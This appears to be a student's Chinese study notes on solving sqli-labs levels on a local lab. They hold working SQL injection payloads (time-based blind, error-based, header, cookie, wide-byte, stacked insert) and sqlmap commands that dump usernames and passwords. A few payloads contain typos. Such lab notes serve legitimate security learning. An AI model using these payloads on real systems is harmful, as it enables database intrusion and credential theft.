# 9单引号时间盲注
时间盲注：通过返回时间来确定是否有该符号【有'情况下id后面跟‘浏览器页面会返回较慢（左上角会转几圈）】
  sleep（）是*等待几秒
if(A,B,C)`：MySQL 的三元判断

- 如果 `A` 为真 → 执行 `B`，也就是 `sleep(5)`
- 如果 `A` 为假 → 执行 `C`，也就是 `1`，啥延时都没有
get
1.```
http://127.0.0.1/sqli-labs/Less-9/?==🟡id=1%27%20and%20if(length(database())=8,sleep(5),1)%20%23==
卡住就是对的（payload语句）
2
```
http://127.0.0.1/sqli-labs/Less-9/?id=1%27%20and%20if(ascii(substr(database(),1,1))=115,sleep(5),1)%20%23
```
substr(str, pos, len)
- **`str`**：要截取的原始字符串
- **`pos`**：起始位置，⚠️ MySQL 这里是从 **1** 开始数，不是从 0
- **`len`**：要取出多少个字符
ascii代表后面要用asc码值
3猜表是把column换成table
limit0，1意思是从第0个开始取一条
猜字段
```
http://127.0.0.1/sqli-labs/Less-9/?id=1%27%20and%20if(ascii(substr((select%20column_name%20from%20information_schema.columns%20where%20table_schema=%27security%27%20and%20table_name=%27users%27%20limit%200,1),1,1))=105,sleep(5),1)%20%23
```
## **burp**（方便看响应时间）
1.新增临时项目
2.在内置代理浏览器里面打开网址，打开http历史记录![[Pasted image 20261110173919.png]]第二个右键打开repeater
![[Pasted image 20261110173950.png]]
手动改这一部分~~==🟡1‘andsleep(5)不能有空格==~~and和sleep有空格，但是不知道为什么不识别1%27%20and%20sleep%285%29%20and%20%27a%27%3D%27a用这个让他自动识别
这是确定第一位是s
1%27and(if(substr(database(),1,1)%3D%27s%27,sleep(5),1))and(%27a%27%3D%27a%27)%23（手动爆破和网页类似）
### **Burp Intruder**
四种爆破：
1.Sniper
只用一套载荷列表，每次只替换其中一个位置，其余位置保持原值，轮流打每一处标记点
适合：单点注入、单点爆破（你现在只标记 ASCII 数字，就用这个）、逐个参数测注入
2.Battering ram
同样只有一套载荷；每一次发包，把同一个载荷同时塞进全部标记位置
适合：要求多处参数内容必须相同，比如：账号和密码必须填一样的值、
3.Pitchfork
有几个标记位置，就要准备几套独立载荷；按顺序一一对应取出，不会交叉组合
适合：账号字典、密码字典一一配对爆破
4.Cluster bomb
多套载荷，做笛卡尔积，所有组合全部跑一遍
适合：账号密码无配对关系，全部组合尝试

载荷（Payload），就是要往请求里塞进去、用来做测试的那一段内容。
~~(一)尝试爆破~~
~~1.内嵌浏览器抓到后右键sendto intruder~~
~~2.把第一行改成GET /sqli-labs/Less-9/?id=1'%20and%20if(ascii(substr(database(),1,1))=§115§,sleep(5),1)%23 HTTP/1.1~~
~~然后讲右侧改成这样~~
~~![[Pasted image 20261112204538.png]]~~
~~第一处说明返回值类型，第二处是number取值范围；下面url选项取消~~
~~url是一个网址，关掉这个是原样传送，否则自动替换（仅适合普通传参）~~
~~![[Pasted image 20261112205013.png]]~~

~~![[Pasted image 20261112205051.png]]~~
~~3~~
~~?id=1' and ascii(substr(database(),2,1)) > §97§%23~~
~~![[Pasted image 20261112212318.png]]~~不知名原因跑不了

（二）手工改包
1.把第一行改成GET /sqli-labs/Less-9/?id=1'%20and%20if(ascii(substr(database(),1,1))=§115§,sleep(5),1)%23 
反应后是5027millis
2.把第一行再改成GET /sqli-labs/Less-9/?id=1'%20and%20if(ascii(substr(database(),1,1))>110,sleep(5),1)%2，我们用二分法来排查，没有延迟说明第二个字符不在110以上![[Pasted image 20261113170213.png]]
一直筛查区间，比如说下一个字符他的ascii再100之后，那么响应对应的时间就在5秒左右（5000millis）以此类推databse（）是security
2我们先查有几张表，猜测4
```
GET /sqli-labs/Less-9/?id=1%27%20and%20if(substr((select%20count(table_name)%20from%20information_schema.tables%20where%20table_schema='security'),1,1)='4',sleep(5),1)%23 HTTP/1.1
```
![[Pasted image 20261113174347.png]]
3.开始猜表名```
GET /sqli-labs/Less-9/?id=1%27%20and%20if(substr((select%20count(table_name)%20from%20information_schema.tables%20where%20table_schema='security'),1,1)='4',sleep(5),1)%23 HTTP/1.1

limit a,b  a是第几个，b是第几条
比如说3，4就是第三个表第四条（是完整一条，比如说去库里表明第一行就是完整的emails）
```
GET /sqli-labs/Less-9/?id=1%27%20and%20if(ascii(substr((select%20table_name%20from%20information_schema.tables%20where%20table_schema='security'%20limit%200,1),1,1))>90,sleep(5),1)%23 HTTP/1.1
Host: 127.0.0.1
```
延迟说明第一个表第一个字符ascii大于90
![[Pasted image 20261113180259.png]]

继续二分发现是e
查询第二个字符m![[Pasted image 20261113180526.png]]这个后面的limit0，1）2，1）0，1是milit中第一张表第一行；2，1是surturb取第二位，取一个字符
以此类推分别是emails,referers,uagents,users
4.再users表里面查
GET /sqli-labs/Less-9/?id=1%27%20and%20if(ascii(substr((select%20column_name%20from%20information_schema.columns%20where%20table_schema='security'%20and%20table_name='users'%20limit%200,1),1,1))>90,sleep(5),1)%23 HTTP/1.1
![[Pasted image 20261113181531.png]]
`limit` 在这里用来切换不同字段：

- `limit 0,1` → `id`
- `limit 1,1` → `username`
- `limit 2,1` → `password``
GET /sqli-labs/Less-9/?id=1%27%20and%20if(ascii(substr((select%20username%20from%20users%20limit%200,1),1,1))>90,sleep(5),1)%23 HTTP/1.1继续猜username和passward
##### （三）sqlmap
```
py -3 sqlmap.py -u "http://127.0.0.1/sqli-labs/Less-9/?id=1" --technique=T -D security -T users -C username,password --batch
```
库
```
py -3 sqlmap.py -u "http://127.0.0.1/sqli-labs/Less-9/?id=1" --technique=T --dbs --time-sec=5 --batch --flush-session
```
表
```
py -3 sqlmap.py -u "http://127.0.0.1/sqli-labs/Less-9/?id=1" --technique=T -D security --tables --time-sec=5 --batch --flush-session
```
![[Pasted image 20261113192737.png]]![[Pasted image 20261113203007.png]]10双引号时间盲注
## 11post单引号

get注入是把参数放在url后面，id是get注入点；
post参数放在http请求体后
**请求头**是给服务器看的 “快递标签”（地址、浏览器信息、编码） 告诉服务器怎么处理这次请求（规则、属性）
**请求体**就是快递包裹里面装的货物（提交的数据）发给服务器的实际数据
1.输入'显示mysql语法错误，r输入
```
' or 1=1 #
```（or和1中间有空格）
#绕过密码登录（但是还是要随便填一个)```
```
2.Usename输入(查库)
```
' and updatexml(1,concat(0x7e,database(),0x7e),1) #
```
![[Pasted image 20261120163915.png]]
查表```
' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1) #```
![[Pasted image 20261120164142.png]]
查字段```
' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema='security' and table_name='users'),0x7e),1) #```
![[Pasted image 20261120164204.png]]
爆密码（updatexml 最多 32 字符，长内容要 mid 分段```
' and updatexml(1,concat(0x7e,(select mid(group_concat(username,0x7e,password),1,32) from users),0x7e),1) #```
![[Pasted image 20261120164224.png]]
## 12post双引号括号
1.万能绕过原理
原始```
SELECT username,password FROM users WHERE username=("$uname") AND password=("$passwd") LIMIT 0,1```
绕过
```
SELECT username,password FROM users WHERE username=("") or 1=1 *") AND password=("123") LIMIT 0,1* ```
#后面全部无效```
```
2.库'and updatexml(1,concat(0x7e,database(),0x7e),1)#
表' and updataxml(1,concat(0x73,(select group_concat(column_name)from information_schema.columns where table_schema='secuity' and table_name='users')，0x7e,1)#
## 13post')
闭合测试时候如果是错误的就没有回显；正确的回显示你的mysql语法错误
1.相较于前两道题，这道题在绕过登陆时候没有回显
## 15忙注
1.先确认闭合+绕过
2.猜长度
```
' or length(database())=8 #
```
![[Pasted image 20261120180539.png]]
```
' or ascii(substr((select 你要查的内容),第几位,1))=ascii数字 #
```
```
eg 表名
 ' or ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))=101 #
```
3.sqlmap在D:\appuse\web\sqlmap-master\sqlmap.py
先进入目录```
cd D:\appuse\web\sqlmap-master```
然后用不了，sqlmap不擅长处理有图片返回信息
4.去burp里面抓包（一定是抓post包，也就是一级再username和passwaed输入信息后的网页抓包否则是get）比如我们都输入1，那么在请求主体里面我们就能看见
![[Pasted image 20261120184607.png]]
把raw里面都复制到sqlmap里新建文件夹less15里面。
D:\appuse\web\sqlmap-master>py -3 sqlmap.py -r less15.txt -p uname --level=5 --risk=3 --sql-query="select username,password from security.users" --batch![[Pasted image 20261120191323.png]]运行完可以进行脱库（把数据拿到本地）
```
sqlmap -r post.txt -D security -T users --dump
```
- `-r less15.txt`：读取你 Burp 抓的 POST 包
- `-D security`：指定数据库
- `-T users`：指定表
- `--dump`：导出数据
- `--time-sec=2`：时间盲注延迟 2 秒（Less15 适合）
- `--batch`：自动默认回答，不用手动输 y
 ![[Pasted image 20261120200144.png|296]]
 dump里面保存的是数据
 ![[Pasted image 20261120200246.png|291]]
log是注入原始记录；
session.sqlite（核心会话库） sqlite 数据库文件，存着 sqlmap 已经猜出来的所有结                 果跑同一个目标，sqlmap 直接读这个文件，不会从头重新盲注，节省时间；session.sqlite-shm、session.sqlite-wal这两个是 sqlite 的临时日志文件
         - `-wal`：Write-Ahead Log，预写日志，正在写入数据的时候，数据先存在这里
         - `-shm`：共享内存文件，用来同步读写 程序正常结束后，这两个一般会自动合并回 session.sqlite；中途强制 Ctrl+C 关掉 sqlmap，它们会留在目录里。
**==🟡记得下次输出时候把它弄到d盘文件夹里，否则就在默认c盘appdata里==**
## 16 "")
1.如果用burp的话还是内嵌浏览器打开，拦截，post方法，右键发送到reapter，更改uname后面内容
```
uname=admin")/**/and/**/if(substr(database(),1,1)='s',sleep(3),1)#&passwd=1&submit=Submit
```
//在这是因为即使用%20来表达空格还是会出错，而mysql会把//默认为空格
*布尔盲注判断语句是if(条件,1,0)；一般1为真，0为假，前者页面正常*
*时间盲注是if(条件,sleep(3),1)*
2.
```
sqlmap -u "http://127.0.0.1/sqli-labs/Less-16/" --data="uname=1&passwd=1&submit=Submit" -p uname --technique=T --batch
```
参数说明：
- `-u`：目标 url
- `--data`：POST 表单数据
- `-p uname`：只测试 uname 参数
- `--technique=T`：**强制只用时间盲注**（T=time），避开布尔 / 联合检测
- `--batch`：自动回答 y/n，不用手动交互
或者burp打开复制raw到sqlmap新建文本文档里面参数说明：
全部查询
```
sqlmap -r less16.txt -p uname --technique=T -D security -T users --dump --batch
```
部分查询
```
# 查所有库
--dbs
# 查当前库
--current-db
# 查security库的表
-D security --tables
# 查users表的字段
-D security -T users --columns
# 拖用户名密码数据
-D security -T users --dump
```
## 17修改密码
1.必须要有一个真实的用户名，然后password里面写
爆库
```
1' and updatexml(1,concat(0x7e,database(),0x7e),1)#```
```
updatexml （占位，注入，占位）第二个参数要求是合法的 XPath 路径。 我们故意把查询到的库名塞进去，它不是合法路径，MySQL 就报错，并且把这个非法内容打印到页面上。
爆表
```
1' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)#
```
字段
```
1' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'),0x7e),1)#
```
mysql不允许边改表边查表，所以我们查询时候得给他加一些东西```
select concat(username,0x3a,password) from (select * from users) as t  先读表，把表放t```
## 18user-agent头注入（用户代理）
http请求头
1.Host指定目标服务器域名；
2**Content-Type** 告诉服务器，请求体是什么格式。
3.**Cookie** 存放会话、身份凭证（sessionid、登录凭证），44
4.**Referer** 代表你从哪个页面跳转过来的
5**Accept** 客户端能接收什么类型的响应数据
6.**Content-Length** 请求体（POST 数据）的字节长度，Burp repeater 经常踩坑的头，写错会解析异常。
这个题是改ua头的，把user-agent后面改为```
User-Agent: test' and extractvalue(1,concat(0x7e,database(),0x7e)) and '1'='1```
爆表
```
User-Agent: test' and extractvalue(1,concat(0x7e,(select table_name from information_schema.tables where table_schema=database() limit 0,1),0x7e)) and '1'='1
```
字段```
User-Agent: test' and extractvalue(1,concat(0x7e,(select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),0x7e)) and '1'='1```
读取
```
User-Agent: test' and extractvalue(1,concat(0x7e,(select concat(username,0x7e,password) from users limit 0,1),0x7e)) and '1'='1
```
```
extractvalue(XML文档, XPath路径)
```
用的依旧是xpath不合法打印
## 19.修稿refer头文件
## 20.cookie注入
http请求和服务器是一来一回，并且是不会保存历史的（无状态）；cookie的存在就是为了保存这个的；其中的sessionid是cookie里面“钥匙”
session是服务器上保存的数据；
浏览器问服务器要页面 → 服务器不认识你 → 登录成功后服务器给浏览器发一张纸条（Cookie，里面带 sessionid）→ 之后每次浏览器上门都主动递上纸条 → 服务器凭纸条查到服务器上存好的你的登录信息

有关cookie的有两种：（1）会话劫持：cookie里面已经有sessionid，我们改成一个别人已经登陆好的、有效的sessionid，服务器查到对应的session就以为我们是已经登录好的用户
（2）cookie注入（拼接）
和get、post一样，拼到sql里面来欺骗数据库查询
- **Set-Cookie（响应头）：服务器下发，让浏览器保存**
- **Cookie（请求头）：浏览器上交，带给服务器**
1.现在内嵌浏览器登录，页面也登录进去获得post界面，然后放行，放行后获得get请求，我们把这个post后的个体请求体发送到重放器
![[Pasted image 20261203174911.png]]
我们取repeater里面再cookie：uname=admin后面加'，发送
![[Pasted image 20261203175221.png]]
后面可以用union（回显位自己显示）或者报错注入（错误答案一起出）

## 32.宽字节
有过滤函数（该题时遇到'会在前面加一个/（%5c）；宽字节指有些文字（中文、日文等）一个字需要 **2 个或更多字节** 来表示
- 规则：如果第一个字节 ≥ `0x80`，就认为它是一个汉字的开头，**再拿后面紧跟的 1 个字节和它拼成一个汉字**。
- 两个字节合在一起才是一个完整字符，单独拿出来没有意义。
- mysql的GBK规则遇到一个字节数值>=0x80时，判定这个为多字节字符
%df%5c%27-->0xdf,0x5c,0x27(0x代表十六进制)

## 38.堆叠
- `union`：是把查询结果拼到同一条 SELECT 里，只能查数据；
- **堆叠（stacked）**：靠 `;` 分号，结束第一条 SQL，新开一条完全独立的 SQL；因为后端用了 `mysqli_multi_query()`，支持一次性跑多条语句，可以 `insert / update / delete / create` 等，不只是查询
1.union是```
?id=1' order by 3 --+
?id=-1' union select 1,version(),database() --+```
堆叠是```
?id=1'; insert into users(id,username,password) values(99,'test','123456') --+```
insert:用来写第二条（只是标识可以不写）；
users是表名；
values是users的字段填值（==🟡字符串（用户名、密码）要加单引号==）字段填写类型要一致
类型可以试或者union或者
用desc查（会输出每一列类型）但是只显示一条，可以多条发送
```
desc users;
```

## 24.二次注入
（*输入先保存到数据库，后面另一个功能读出这条数据再拼 SQL，这时才触发注入）登陆页面有过滤，不让写payload*

1.先取注册，注册时候user最后要是符号和%23
- **第一次（注册）**：提交 payload，这时后端会做==🟢转义==，不会当场注入；但是这条恶意字符串被保存到数据库里，相当于 “埋下埋伏”；
- **第二次（修改密码）**：程序从数据库 /==🟡session 取出==这个用户名，直接拼进 SQL，**这里不再二次转义**，于是 payload 生效，注入触发。


## sqlmap常用参数
| 参数               | 作用                    |
| ---------------- | --------------------- |
| `--dbs`          | 列出所有数据库               |
| `-D 库名`          | 指定数据库                 |
| `--tables`       | 列出这个库里面所有表            |
| `-T 表名`          | 指定表                   |
| `--columns`      | 列出表里面的字段              |
| `--dump`         | 导出表里面的数据（拖库）          |
| `--dump-all`     | 导出全部库表数据，很慢           |
| `--current-db`   | 查当前正在使用的数据库           |
| `--current-user` | 查数据库当前账号              |
| `--version`      | 查 MySQL 版本            |
| `--batch`        | 全部默认回答，不用手动一路回车，跑脚本必备 |
| `--threads 5`    | 多线程，加快速度，不要开太大        |
| `--timeout 10`   | 请求超时时间                |
| `--delay 1`      | 每次请求间隔 1 秒，防止打崩靶场     |
| `--technique=U`  | 只用 Union 联合注入         |
| `--technique=E`  | 只用 Error-based 报错注入   |
| `--technique=B`  | 布尔盲注                  |
| `--technique=T`  | 时间延时盲注                |
| `-technique=UE`  | 同时使用联合 + 报错           |

--level 详细度
- **level 1（默认）**：只测 URL 里 GET 参数、POST 里的参数。**不会测 Cookie、UA、Referer**。
- **level 2**：在 1 的基础上，增加检测 **Cookie**。所以 Less‑20（Cookie 注入）至少要 `--level 2`。
- **level 3**：再加检测 `User-Agent`、`Referer` 这类请求头注入。